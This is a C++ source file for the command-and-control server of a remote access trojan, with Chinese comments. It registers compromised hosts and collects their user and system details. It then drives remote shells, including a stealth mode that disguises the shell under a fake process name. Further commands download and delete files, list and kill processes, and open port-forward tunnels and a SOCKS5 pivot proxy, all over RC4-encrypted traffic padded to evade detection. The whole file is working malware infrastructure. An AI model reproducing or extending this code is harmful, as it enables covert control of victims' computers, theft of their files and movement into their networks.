#define _WINSOCK_DEPRECATED_NO_WARNINGS
#include "RATServer.h"
#include "Socks5Server.h"
#include "rc4.h"
#include <thread>
#include <iostream>

RATServer::RATServer() : running(false), next_id(1), next_tunnel_id(1), next_conn_id(1), 
                         server_sock(INVALID_SOCKET), port(0), socks5_server(nullptr) {
    WSADATA wsa;
    WSAStartup(MAKEWORD(2, 2), &wsa);
    socks5_server = new Socks5Server(this);
}

RATServer::~RATServer() {
    Stop();
    if (socks5_server) {
        delete socks5_server;
        socks5_server = nullptr;
    }
    WSACleanup();
}

bool RATServer::Start(uint16_t port_, const std::string& comm_key) {
    default_comm_key = comm_key;
    if (running.load()) return false;
    
    port = port_;
    server_sock = socket(AF_INET, SOCK_STREAM, 0);
    if (server_sock == INVALID_SOCKET) return false;
    
    int reuse = 1;
    setsockopt(server_sock, SOL_SOCKET, SO_REUSEADDR, (char*)&reuse, sizeof(reuse));
    
    struct sockaddr_in addr;
    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_addr.s_addr = INADDR_ANY;
    addr.sin_port = htons(port);
    
    if (bind(server_sock, (struct sockaddr*)&addr, sizeof(addr)) < 0) {
        closesocket(server_sock);
        server_sock = INVALID_SOCKET;
        return false;
    }
    
    if (listen(server_sock, 10) < 0) {
        closesocket(server_sock);
        server_sock = INVALID_SOCKET;
        return false;
    }
    
    running.store(true);
    std::thread(&RATServer::AcceptThread, this).detach();
    
    std::cout << "[+] Server started on port " << port << std::endl;
    return true;
}

void RATServer::Stop() {
    running.store(false);
    if (server_sock != INVALID_SOCKET) {
        closesocket(server_sock);
        server_sock = INVALID_SOCKET;
    }
    clients.clear();
}

void RATServer::AcceptThread() {
    while (running.load()) {
        fd_set fds;
        FD_ZERO(&fds);
        FD_SET(server_sock, &fds);
        
        struct timeval tv = {0, 100000};
        if (select((int)server_sock + 1, &fds, NULL, NULL, &tv) <= 0) continue;
        
        struct sockaddr_in client_addr;
        int addr_len = sizeof(client_addr);
        SOCKET client_sock = accept(server_sock, (struct sockaddr*)&client_addr, &addr_len);
        
        if (client_sock == INVALID_SOCKET) continue;
        
        auto client = std::make_shared<Client>();
        client->id = next_id.fetch_add(1);
        client->sock = client_sock;
        
        char ip[INET_ADDRSTRLEN];
        inet_ntop(AF_INET, &client_addr.sin_addr, ip, sizeof(ip));
        client->ip = ip;
        client->connect_time = time(NULL);
        client->last_heartbeat = time(NULL);
        client->connected = true;
        client->comm_key = default_comm_key; // 设置默认密钥
        
        clients[client->id] = client;
        
        std::cout << "[+] Client " << client->id << " connected from " << ip << std::endl;
        
        std::thread(&RATServer::ClientThread, this, client).detach();
    }
}

void RATServer::ClientThread(std::shared_ptr<Client> client) {
    char buf[131072]; // 128KB缓冲区
    
    while (client->connected && running.load()) {
        PacketHeader hdr;
        int ret = RecvPacket(client->sock, &hdr, buf, sizeof(buf) - 1);
        
        if (ret < 0) {
            std::cout << "[-] Client " << client->id << " recv error" << std::endl;
            break;
        }
        
        if (ret == 0) {
            // timeout check (3分钟超时，给大文件传输足够时间)
            if (time(NULL) - client->last_heartbeat > 180) {
                std::cout << "[-] Client " << client->id << " timeout" << std::endl;
                break;
            }
            continue;
        }
        
        client->last_heartbeat = time(NULL);
        
        switch (hdr.type) {
            case PKT_CLIENT_INFO:
                if (hdr.length == sizeof(ClientInfoPacket)) {
                    ClientInfoPacket* info = (ClientInfoPacket*)buf;
                    client->hostname = info->hostname;
                    client->username = info->username;
                    client->os_info = info->os_info;
                    client->pid = info->pid;
                    std::cout << "[*] Client " << client->id << " info: " 
                             << client->hostname << " / " << client->username << std::endl;
                    
                    // 触发配置加载回调（通过一个全局函数指针）
                    extern void OnClientInfoReceived(uint32_t client_id);
                    OnClientInfoReceived(client->id);
                }
                break;
                
            case PKT_HEARTBEAT:
                SendPacket(client->sock, PKT_HEARTBEAT, NULL, 0);
                break;
                
            case PKT_SHELL_OUTPUT:
                client->shell_output.append(buf, hdr.length);
                // 限制输出缓冲区大小（增大到500KB）
                if (client->shell_output.size() > 500000) {
                    client->shell_output.erase(0, client->shell_output.size() - 400000);
                }
                break;
                
            case PKT_FILE_LIST_RESP:
                client->file_list = buf;
                break;
            
            case PKT_FILE_CHUNK: {
                // 接收文件块
                if (hdr.length < sizeof(FileChunkHeader)) {
                    // 错误消息
                    std::cout << "[!] File chunk error: " << std::string(buf, hdr.length) << std::endl;
                    break;
                }
                
                FileChunkHeader* chunk_hdr = (FileChunkHeader*)buf;
                uint8_t* chunk_data = (uint8_t*)(buf + sizeof(FileChunkHeader));
                
                // 第一个块：初始化
                if (chunk_hdr->chunk_id == 0) {
                    client->downloaded_file.clear();
                    client->downloaded_file.reserve(chunk_hdr->file_size);
                    client->download_total_chunks = chunk_hdr->total_chunks;
                    client->download_received_chunks = 0;
                }
                
                // 追加数据
                client->downloaded_file.insert(client->downloaded_file.end(),
                                              chunk_data, 
                                              chunk_data + chunk_hdr->chunk_size);
                client->download_received_chunks++;
                
                std::cout << "[*] Chunk " << chunk_hdr->chunk_id + 1 << "/" 
                         << chunk_hdr->total_chunks << " received" << std::endl;
                
                break;
            }
            
            case PKT_FILE_DELETE_RSP:
                std::cout << "[*] File delete: " << std::string(buf, hdr.length) << std::endl;
                break;
            
            case PKT_FILE_CHMOD_RSP: {
                if (hdr.length >= sizeof(FileChmodRespPacket)) {
                    FileChmodRespPacket* resp = (FileChmodRespPacket*)buf;
                    if (resp->success) {
                        std::cout << "[+] " << resp->message << std::endl;
                    } else {
                        std::cout << "[-] " << resp->message << std::endl;
                    }
                }
                break;
            }
            
            case PKT_FILE_TOUCH_RSP: {
                if (hdr.length >= sizeof(FileTouchRespPacket)) {
                    FileTouchRespPacket* resp = (FileTouchRespPacket*)buf;
                    if (resp->success) {
                        std::cout << "[+] " << resp->message << std::endl;
                    } else {
                        std::cout << "[-] " << resp->message << std::endl;
                    }
                }
                break;
            }
            
            case PKT_SYSINFO_RESP: {
                if (hdr.length >= sizeof(SysInfoPacket)) {
                    memcpy(&client->sysinfo, buf, sizeof(SysInfoPacket));
                    client->sysinfo_loaded = true;
                    std::cout << "[+] System info received from client " << client->id << std::endl;
                }
                break;
            }
            
            case PKT_PROCESS_LIST_RESP: {
                if (hdr.length >= sizeof(ProcessListPacket)) {
                    ProcessListPacket* pkt = (ProcessListPacket*)buf;
                    client->process_list.clear();
                    if (pkt->count > 0 && hdr.length >= sizeof(ProcessListPacket) + pkt->count * sizeof(ProcessItem)) {
                        ProcessItem* items = (ProcessItem*)(buf + sizeof(ProcessListPacket));
                        for (uint32_t i = 0; i < pkt->count; i++) {
                            client->process_list.push_back(items[i]);
                        }
                    }
                    client->process_list_loaded = true;
                    std::cout << "[+] Process list received: " << pkt->count << " processes" << std::endl;
                }
                break;
            }
            
            case PKT_PROCESS_KILL_RESP: {
                if (hdr.length >= sizeof(ProcessKillRespPacket)) {
                    ProcessKillRespPacket* resp = (ProcessKillRespPacket*)buf;
                    std::cout << "[*] Kill process " << resp->pid << ": " << resp->message << std::endl;
                }
                break;
            }
            
            case PKT_NETSTAT_RESP: {
                if (hdr.length >= sizeof(NetStatPacket)) {
                    NetStatPacket* pkt = (NetStatPacket*)buf;
                    client->netstat_list.clear();
                    if (pkt->count > 0 && hdr.length >= sizeof(NetStatPacket) + pkt->count * sizeof(NetStatItem)) {
                        NetStatItem* items = (NetStatItem*)(buf + sizeof(NetStatPacket));
                        for (uint32_t i = 0; i < pkt->count; i++) {
                            client->netstat_list.push_back(items[i]);
                        }
                    }
                    client->netstat_list_loaded = true;
                    std::cout << "[+] Network connections received: " << pkt->count << " connections" << std::endl;
                }
                break;
            }
            
            case PKT_PORT_FWD_CONNECT: {
                if (hdr.length >= sizeof(PortForwardConnectPacket)) {
                    PortForwardConnectPacket* pkt = (PortForwardConnectPacket*)buf;
                    HandlePortForwardConnect(pkt->tunnel_id, pkt->conn_id);
                }
                break;
            }
            
            case PKT_PORT_FWD_DATA: {
                if (hdr.length >= sizeof(PortForwardDataPacket)) {
                    PortForwardDataPacket* pkt = (PortForwardDataPacket*)buf;
                    uint8_t* data = (uint8_t*)(buf + sizeof(PortForwardDataPacket));
                    HandlePortForwardData(pkt->tunnel_id, pkt->conn_id, data, pkt->data_len);
                }
                break;
            }
            
            case PKT_PORT_FWD_CLOSE: {
                if (hdr.length >= sizeof(PortForwardClosePacket)) {
                    PortForwardClosePacket* pkt = (PortForwardClosePacket*)buf;
                    HandlePortForwardClose(pkt->tunnel_id, pkt->conn_id);
                }
                break;
            }
            
            case PKT_SOCKS5_CONNECT: {
                // 客户端返回连接结果
                struct {
                    uint32_t proxy_id;
                    uint32_t conn_id;
                    uint8_t result;
                } *response = (decltype(response))buf;
                
                if (hdr.length >= sizeof(*response) && socks5_server) {
                    socks5_server->HandleConnect(response->proxy_id, response->conn_id, response->result);
                }
                break;
            }
            
            case PKT_SOCKS5_DATA: {
                if (hdr.length >= sizeof(Socks5DataPacket)) {
                    Socks5DataPacket* pkt = (Socks5DataPacket*)buf;
                    uint8_t* data = (uint8_t*)(buf + sizeof(Socks5DataPacket));
                    if (socks5_server) {
                        socks5_server->HandleData(pkt->proxy_id, pkt->conn_id, data, pkt->data_len);
                    }
                }
                break;
            }
            
            case PKT_SOCKS5_CLOSE: {
                if (hdr.length >= sizeof(Socks5ClosePacket)) {
                    Socks5ClosePacket* pkt = (Socks5ClosePacket*)buf;
                    if (socks5_server) {
                        socks5_server->HandleClose(pkt->proxy_id, pkt->conn_id);
                    }
                }
                break;
            }
        }
    }
    
    client->connected = false;
    closesocket(client->sock);
    std::cout << "[*] Client " << client->id << " disconnected" << std::endl;
}

int RATServer::SendPacket(SOCKET sock, uint8_t type, const void* data, uint32_t len) {
    PacketHeader hdr;
    hdr.magic = 0x52415443;
    hdr.type = type;
    hdr.length = len;
    
    // 随机填充长度 (0-255字节，用于流量混淆)
    hdr.padding = rand() % 256;
    
    // 发送头部
    if (send(sock, (char*)&hdr, sizeof(hdr), 0) != sizeof(hdr)) return -1;
    
    // 加密并发送数据
    if (len > 0 && data) {
        // 查找客户端获取密钥
        std::string key;
        for (auto& pair : clients) {
            if (pair.second && pair.second->sock == sock && pair.second->connected) {
                key = pair.second->comm_key;
                break;
            }
        }
        
        uint8_t* encrypted = (uint8_t*)malloc(len);
        if (!encrypted) return -1;
        
        // 使用RC4加密
        if (!key.empty()) {
            rc4_crypt((uint8_t*)key.c_str(), key.length(), 
                     (const uint8_t*)data, encrypted, len);
        } else {
            memcpy(encrypted, data, len);
        }
        
        // 循环发送
        uint32_t sent = 0;
        while (sent < len) {
            int n = send(sock, (char*)(encrypted + sent), len - sent, 0);
            if (n <= 0) {
                free(encrypted);
                return -1;
            }
            sent += n;
        }
        free(encrypted);
    }
    
    // 发送随机填充数据 (流量混淆)
    if (hdr.padding > 0) {
        uint8_t* padding = (uint8_t*)malloc(hdr.padding);
        if (padding) {
            // 生成随机数据
            for (int i = 0; i < hdr.padding; i++) {
                padding[i] = rand() % 256;
            }
            send(sock, (char*)padding, hdr.padding, 0); // 忽略错误
            free(padding);
        }
    }
    
    return 0;
}

int RATServer::RecvPacket(SOCKET sock, PacketHeader* hdr, char* buf, uint32_t buf_size) {
    fd_set fds;
    FD_ZERO(&fds);
    FD_SET(sock, &fds);
    
    struct timeval tv = {0, 100000};
    if (select((int)sock + 1, &fds, NULL, NULL, &tv) <= 0) return 0;
    
    // 循环接收头部（确保完整接收）
    uint32_t hdr_received = 0;
    while (hdr_received < sizeof(*hdr)) {
        int n = recv(sock, (char*)hdr + hdr_received, sizeof(*hdr) - hdr_received, 0);
        if (n <= 0) return -1;
        hdr_received += n;
    }
    
    if (hdr->magic != 0x52415443) {
        std::cout << "[!] Invalid magic: 0x" << std::hex << hdr->magic << std::dec << std::endl;
        return -1;
    }
    
    if (hdr->length > 0) {
        if (hdr->length > buf_size) {
            std::cout << "[!] Packet too large: " << hdr->length << " > " << buf_size << std::endl;
            return -1;
        }
        
        // 查找客户端获取密钥
        std::string key;
        for (auto& pair : clients) {
            if (pair.second && pair.second->sock == sock && pair.second->connected) {
                key = pair.second->comm_key;
                break;
            }
        }
        
        uint8_t* encrypted = (uint8_t*)malloc(hdr->length);
        if (!encrypted) return -1;
        
        // 循环接收
        uint32_t received = 0;
        while (received < hdr->length) {
            int n = recv(sock, (char*)(encrypted + received), hdr->length - received, 0);
            if (n <= 0) {
                std::cout << "[!] Recv data failed at " << received << "/" << hdr->length << std::endl;
                free(encrypted);
                return -1;
            }
            received += n;
        }
        
        // 使用RC4解密
        if (!key.empty()) {
            rc4_crypt((uint8_t*)key.c_str(), key.length(), 
                     encrypted, (uint8_t*)buf, hdr->length);
        } else {
            memcpy(buf, encrypted, hdr->length);
        }
        
        free(encrypted);
        buf[hdr->length] = 0;
    }
    
    // 跳过填充数据 (流量混淆)
    if (hdr->padding > 0) {
        uint8_t* padding = (uint8_t*)malloc(hdr->padding);
        if (padding) {
            uint16_t received = 0;
            while (received < hdr->padding) {
                int n = recv(sock, (char*)(padding + received), hdr->padding - received, 0);
                if (n <= 0) {
                    free(padding);
                    return 1; // 数据已接收，只是填充接收失败，不算错误
                }
                received += n;
            }
            free(padding);
        }
    }
    
    return 1;
}

std::vector<std::shared_ptr<Client>> RATServer::GetClients() {
    std::vector<std::shared_ptr<Client>> result;
    for (auto& pair : clients) {
        if (pair.second && pair.second->connected) {
            result.push_back(pair.second);
        }
    }
    return result;
}

std::shared_ptr<Client> RATServer::GetClient(uint32_t id) {
    auto it = clients.find(id);
    return (it != clients.end()) ? it->second : nullptr;
}

void RATServer::StartShell(uint32_t client_id, const std::string& shell_cmd, bool use_memfd, const std::string& fake_name) {
    auto client = GetClient(client_id);
    if (client && client->connected) {
        ShellStartPacket pkt;
        memset(&pkt, 0, sizeof(pkt));
        pkt.use_memfd = use_memfd ? 1 : 0;
        strncpy_s(pkt.shell_path, sizeof(pkt.shell_path), shell_cmd.c_str(), _TRUNCATE);
        strncpy_s(pkt.fake_name, sizeof(pkt.fake_name), fake_name.c_str(), _TRUNCATE);
        
        SendPacket(client->sock, PKT_SHELL_START, &pkt, sizeof(pkt));
        client->shell_running = true;
        client->shell_output.clear();
        std::cout << "[*] Started shell on client " << client_id << ": " << shell_cmd;
        if (use_memfd) {
            std::cout << " (Stealth mode, disguised as: " << fake_name << ")";
        }
        std::cout << std::endl;
    }
}

void RATServer::StopShell(uint32_t client_id) {
    auto client = GetClient(client_id);
    if (client && client->connected) {
        SendPacket(client->sock, PKT_SHELL_STOP, NULL, 0);
        client->shell_running = false;
        std::cout << "[*] Stopped shell on client " << client_id << std::endl;
    }
}

void RATServer::SendShellInput(uint32_t client_id, const std::string& input) {
    auto client = GetClient(client_id);
    if (client && client->connected && client->shell_running) {
        SendPacket(client->sock, PKT_SHELL_INPUT, input.c_str(), (uint32_t)input.length());
    }
}

void RATServer::RequestFileList(uint32_t client_id, const std::string& path) {
    auto client = GetClient(client_id);
    if (client && client->connected) {
        SendPacket(client->sock, PKT_FILE_LIST_REQ, path.c_str(), (uint32_t)path.length());
    }
}

void RATServer::DownloadFile(uint32_t client_id, const std::string& filepath) {
    auto client = GetClient(client_id);
    if (client && client->connected) {
        client->downloaded_file.clear();
        SendPacket(client->sock, PKT_FILE_DOWNLOAD_REQ, filepath.c_str(), (uint32_t)filepath.length());
    }
}

void RATServer::DeleteFile(uint32_t client_id, const std::string& filepath) {
    auto client = GetClient(client_id);
    if (client && client->connected) {
        SendPacket(client->sock, PKT_FILE_DELETE_REQ, filepath.c_str(), (uint32_t)filepath.length());
    }
}

void RATServer::ExitClient(uint32_t client_id) {
    auto client = GetClient(client_id);
    if (client && client->connected) {
        SendPacket(client->sock, PKT_CLIENT_EXIT, NULL, 0);
    }
}

int RATServer::GetOnlineCount() {
    int count = 0;
    for (auto& pair : clients) {
        if (pair.second && pair.second->connected) count++;
    }
    return count;
}

int RATServer::GetTotalCount() {
    return (int)clients.size();
}

Socks5Server* RATServer::GetSocks5Server() {
    return socks5_server;
}

// ==================== 端口转发功能 ====================

uint32_t RATServer::StartPortForward(uint32_t client_id, uint8_t type, uint16_t listen_port,
                                      const std::string& target_host, uint16_t target_port) {
    auto client = GetClient(client_id);
    if (!client || !client->connected) {
        return 0;
    }
    
    uint32_t tunnel_id = next_tunnel_id++;
    
    ForwardTunnel* tunnel = new ForwardTunnel;
    tunnel->tunnel_id = tunnel_id;
    tunnel->client_id = client_id;
    tunnel->type = type;
    tunnel->listen_port = listen_port;
    tunnel->target_host = target_host;
    tunnel->target_port = target_port;
    tunnel->listen_sock = INVALID_SOCKET;
    tunnel->accept_thread = nullptr;
    tunnel->running = true;
    
    // 无论Local还是Remote，都要通知客户端创建tunnel（客户端需要知道目标地址）
    PortForwardStartPacket pkt;
    pkt.tunnel_id = tunnel_id;
    pkt.type = type;
    pkt.listen_port = listen_port;
    strncpy_s(pkt.target_host, target_host.c_str(), sizeof(pkt.target_host) - 1);
    pkt.target_port = target_port;
    
    SendPacket(client->sock, PKT_PORT_FWD_START, &pkt, sizeof(pkt));
    
    if (type == 0) {  // Local Forward（服务端监听）
        // 创建监听socket
        SOCKET listen_sock = socket(AF_INET, SOCK_STREAM, 0);
        if (listen_sock == INVALID_SOCKET) {
            delete tunnel;
            return 0;
        }
        
        int opt = 1;
        setsockopt(listen_sock, SOL_SOCKET, SO_REUSEADDR, (char*)&opt, sizeof(opt));
        
        sockaddr_in addr;
        memset(&addr, 0, sizeof(addr));
        addr.sin_family = AF_INET;
        addr.sin_addr.s_addr = INADDR_ANY;
        addr.sin_port = htons(listen_port);
        
        if (bind(listen_sock, (sockaddr*)&addr, sizeof(addr)) == SOCKET_ERROR) {
            closesocket(listen_sock);
            delete tunnel;
            return 0;
        }
        
        if (listen(listen_sock, 10) == SOCKET_ERROR) {
            closesocket(listen_sock);
            delete tunnel;
            return 0;
        }
        
        tunnel->listen_sock = listen_sock;
        
        // 启动接受连接的线程
        tunnel->accept_thread = new std::thread(&RATServer::LocalForwardAcceptThread, this, tunnel);
    }
    
    forward_tunnels[tunnel_id] = tunnel;
    
    std::cout << "[+] Port forward started: tunnel_id=" << tunnel_id << ", type=" << (int)type
              << ", listen=" << listen_port << ", target=" << target_host << ":" << target_port << std::endl;
    
    return tunnel_id;
}

void RATServer::StopPortForward(uint32_t tunnel_id) {
    auto it = forward_tunnels.find(tunnel_id);
    if (it == forward_tunnels.end()) return;
    
    ForwardTunnel* tunnel = it->second;
    tunnel->running = false;
    
    std::vector<std::thread*> threads_to_join;
    
    // 关闭所有连接的socket（触发线程退出）
    for (auto& conn_pair : tunnel->connections) {
        ForwardConnection* conn = conn_pair.second;
        conn->running = false;
        if (conn->sock != INVALID_SOCKET) {
            closesocket(conn->sock);
        }
        if (conn->thread) {
            threads_to_join.push_back(conn->thread);
        }
    }
    
    // 关闭监听socket（触发accept线程退出）
    if (tunnel->listen_sock != INVALID_SOCKET) {
        closesocket(tunnel->listen_sock);
    }
    
    if (tunnel->accept_thread) {
        threads_to_join.push_back(tunnel->accept_thread);
    }
    
    // 从map中移除
    forward_tunnels.erase(it);
    
    // 第二步：在锁外等待线程结束（避免死锁）
    for (auto* thread : threads_to_join) {
        if (thread && thread->joinable()) {
            thread->join();
        }
        delete thread;
    }
    
    // 第三步：清理连接对象
    for (auto& conn_pair : tunnel->connections) {
        delete conn_pair.second;
    }
    tunnel->connections.clear();
    
    // 第四步：通知客户端停止
    if (tunnel->type == 1) {
        auto client = GetClient(tunnel->client_id);
        if (client && client->connected) {
            SendPacket(client->sock, PKT_PORT_FWD_STOP, &tunnel_id, sizeof(tunnel_id));
        }
    }
    
    delete tunnel;
    
    std::cout << "[-] Port forward stopped: tunnel_id=" << tunnel_id << std::endl;
}

std::vector<ForwardTunnelInfo> RATServer::GetPortForwards() {
    std::vector<ForwardTunnelInfo> result;
    
    for (auto& pair : forward_tunnels) {
        ForwardTunnel* tunnel = pair.second;
        if (tunnel) {
            ForwardTunnelInfo info;
            info.tunnel_id = tunnel->tunnel_id;
            info.client_id = tunnel->client_id;
            info.type = tunnel->type;
            info.listen_port = tunnel->listen_port;
            info.target_host = tunnel->target_host;
            info.target_port = tunnel->target_port;
            info.connection_count = tunnel->connections.size();
            result.push_back(info);
        }
    }
    
    return result;
}

ForwardTunnel* RATServer::GetPortForward(uint32_t tunnel_id) {
    // 注意：此函数应该在forward_mutex已被锁定的情况下调用
    // 或者只在不会导致竞态条件的上下文中使用
    auto it = forward_tunnels.find(tunnel_id);
    if (it != forward_tunnels.end()) {
        return it->second;
    }
    return nullptr;
}

// Local Forward接受线程（服务端监听）
void RATServer::LocalForwardAcceptThread(ForwardTunnel* tunnel) {
    while (tunnel->running) {
        fd_set rfds;
        struct timeval tv;
        FD_ZERO(&rfds);
        FD_SET(tunnel->listen_sock, &rfds);
        tv.tv_sec = 1;
        tv.tv_usec = 0;
        
        if (select(0, &rfds, NULL, NULL, &tv) <= 0) {
            continue;
        }
        
        sockaddr_in client_addr;
        int addr_len = sizeof(client_addr);
        SOCKET client_sock = accept(tunnel->listen_sock, (sockaddr*)&client_addr, &addr_len);
        
        if (client_sock == INVALID_SOCKET) continue;
        
        // 生成连接ID
        uint32_t conn_id = next_conn_id++;
        
        // 创建连接对象
        ForwardConnection* conn = new ForwardConnection;
        conn->conn_id = conn_id;
        conn->sock = client_sock;
        conn->tunnel_id = tunnel->tunnel_id;
        conn->client_id = tunnel->client_id;
        conn->running = true;
        
        // 保存连接
        if (!tunnel->running) {
            closesocket(client_sock);
            delete conn;
            break;
        }
        tunnel->connections[conn_id] = conn;
        
        // 通知客户端建立连接（在锁外）
        auto client = GetClient(tunnel->client_id);
        if (client && client->connected) {
            PortForwardConnectPacket pkt;
            pkt.tunnel_id = tunnel->tunnel_id;
            pkt.conn_id = conn_id;
            SendPacket(client->sock, PKT_PORT_FWD_CONNECT, &pkt, sizeof(pkt));
            
            // 启动数据转发线程
            conn->thread = new std::thread(&RATServer::ForwardDataThread, this, conn);
        } else {
            // 客户端不可用，清理连接
            tunnel->connections.erase(conn_id);
            closesocket(client_sock);
            delete conn;
        }
    }
}

// 转发数据线程
void RATServer::ForwardDataThread(ForwardConnection* conn) {
    char buf[8192];
    
    while (conn->running) {
        fd_set rfds;
        struct timeval tv;
        FD_ZERO(&rfds);
        FD_SET(conn->sock, &rfds);
        tv.tv_sec = 1;
        tv.tv_usec = 0;
        
        if (select(0, &rfds, NULL, NULL, &tv) <= 0) {
            continue;
        }
        
        int n = recv(conn->sock, buf, sizeof(buf), 0);
        
        if (n <= 0) {
            // 连接关闭
            auto client = GetClient(conn->client_id);
            if (client && client->connected) {
                PortForwardClosePacket pkt;
                pkt.tunnel_id = conn->tunnel_id;
                pkt.conn_id = conn->conn_id;
                SendPacket(client->sock, PKT_PORT_FWD_CLOSE, &pkt, sizeof(pkt));
            }
            break;
        } else {
            // 转发数据到客户端
            auto client = GetClient(conn->client_id);
            if (client && client->connected) {
                uint8_t* packet_buf = new uint8_t[sizeof(PortForwardDataPacket) + n];
                PortForwardDataPacket* data_pkt = (PortForwardDataPacket*)packet_buf;
                data_pkt->tunnel_id = conn->tunnel_id;
                data_pkt->conn_id = conn->conn_id;
                data_pkt->data_len = n;
                memcpy(packet_buf + sizeof(PortForwardDataPacket), buf, n);
                
                SendPacket(client->sock, PKT_PORT_FWD_DATA, packet_buf, sizeof(PortForwardDataPacket) + n);
                delete[] packet_buf;
            } else {
                break;
            }
        }
    }
}

// 处理客户端的端口转发连接请求（Remote Forward）
void RATServer::HandlePortForwardConnect(uint32_t tunnel_id, uint32_t conn_id) {
    ForwardTunnel* tunnel = GetPortForward(tunnel_id);
    if (!tunnel) return;
    
    std::string target_host = tunnel->target_host;
    uint16_t target_port = tunnel->target_port;
    uint32_t client_id = tunnel->client_id;
    
    // 第二步：创建socket并连接（耗时操作，在锁外进行）
    SOCKET target_sock = socket(AF_INET, SOCK_STREAM, 0);
    if (target_sock == INVALID_SOCKET) {
        auto client = GetClient(client_id);
        if (client && client->connected) {
            PortForwardClosePacket pkt;
            pkt.tunnel_id = tunnel_id;
            pkt.conn_id = conn_id;
            SendPacket(client->sock, PKT_PORT_FWD_CLOSE, &pkt, sizeof(pkt));
        }
        return;
    }
    
    // 解析目标地址
    struct hostent* he = gethostbyname(target_host.c_str());
    if (!he) {
        closesocket(target_sock);
        auto client = GetClient(client_id);
        if (client && client->connected) {
            PortForwardClosePacket pkt;
            pkt.tunnel_id = tunnel_id;
            pkt.conn_id = conn_id;
            SendPacket(client->sock, PKT_PORT_FWD_CLOSE, &pkt, sizeof(pkt));
        }
        return;
    }
    
    sockaddr_in addr;
    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_port = htons(target_port);
    memcpy(&addr.sin_addr, he->h_addr_list[0], he->h_length);
    
    if (connect(target_sock, (sockaddr*)&addr, sizeof(addr)) == SOCKET_ERROR) {
        closesocket(target_sock);
        auto client = GetClient(client_id);
        if (client && client->connected) {
            PortForwardClosePacket pkt;
            pkt.tunnel_id = tunnel_id;
            pkt.conn_id = conn_id;
            SendPacket(client->sock, PKT_PORT_FWD_CLOSE, &pkt, sizeof(pkt));
        }
        return;
    }
    
    // 保存连接
    tunnel = GetPortForward(tunnel_id);
    if (!tunnel) {
        closesocket(target_sock);
        return;
    }
    
    ForwardConnection* conn = new ForwardConnection;
    conn->conn_id = conn_id;
    conn->sock = target_sock;
    conn->tunnel_id = tunnel_id;
    conn->client_id = client_id;
    conn->running = true;
    
    tunnel->connections[conn_id] = conn;
    
    // 启动数据转发线程
    conn->thread = new std::thread(&RATServer::ForwardDataThread, this, conn);
}

// 处理端口转发数据
void RATServer::HandlePortForwardData(uint32_t tunnel_id, uint32_t conn_id, const uint8_t* data, uint32_t len) {
    ForwardTunnel* tunnel = GetPortForward(tunnel_id);
    if (!tunnel) return;
    
    auto conn_it = tunnel->connections.find(conn_id);
    if (conn_it == tunnel->connections.end()) return;
    
    SOCKET target_sock = conn_it->second->sock;
    if (target_sock != INVALID_SOCKET) {
        send(target_sock, (const char*)data, len, 0);
    }
}

// 处理端口转发连接关闭
void RATServer::HandlePortForwardClose(uint32_t tunnel_id, uint32_t conn_id) {
    ForwardTunnel* tunnel = GetPortForward(tunnel_id);
    if (!tunnel) return;
    
    auto conn_it = tunnel->connections.find(conn_id);
    if (conn_it == tunnel->connections.end()) return;
    
    ForwardConnection* conn = conn_it->second;
    conn->running = false;
    
    if (conn->sock != INVALID_SOCKET) {
        closesocket(conn->sock);
    }
    
    std::thread* thread_to_join = conn->thread;
    tunnel->connections.erase(conn_it);
    
    // 等待线程结束
    if (thread_to_join && thread_to_join->joinable()) {
        thread_to_join->join();
        delete thread_to_join;
    }
    
    delete conn;
}

